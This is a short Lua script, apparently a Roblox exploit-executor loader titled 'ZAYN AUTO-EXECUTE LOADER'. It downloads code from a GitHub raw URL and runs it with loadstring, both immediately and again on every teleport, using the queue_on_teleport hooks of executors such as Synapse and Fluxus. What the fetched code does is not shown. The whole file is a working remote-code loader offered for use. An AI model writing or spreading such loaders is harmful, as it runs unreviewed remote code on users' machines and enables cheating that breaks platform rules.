-- ZAYN AUTO-EXECUTE LOADER
local URL = "https://raw.githubusercontent.com/vijaykhakhriya123-dot/JAckson/refs/heads/main/ss"

if not game:IsLoaded() then
	pcall(function() game.Loaded:Wait() end)
end

-- 1. Register auto-execute for next server / teleport
local qot = queue_on_teleport
	or (syn and syn.queue_on_teleport)
	or (fluxus and fluxus.queue_on_teleport)
	or queueonteleport

if type(qot) == "function" then
	pcall(function()
		qot([[
			if not game:IsLoaded() then pcall(function() game.Loaded:Wait() end) end
			task.wait(1)
			loadstring(game:HttpGet("]] .. URL .. [["))()
		]])
	end)
end

-- 2. Execute script right now
task.wait(0.5)
loadstring(game:HttpGet(URL))()
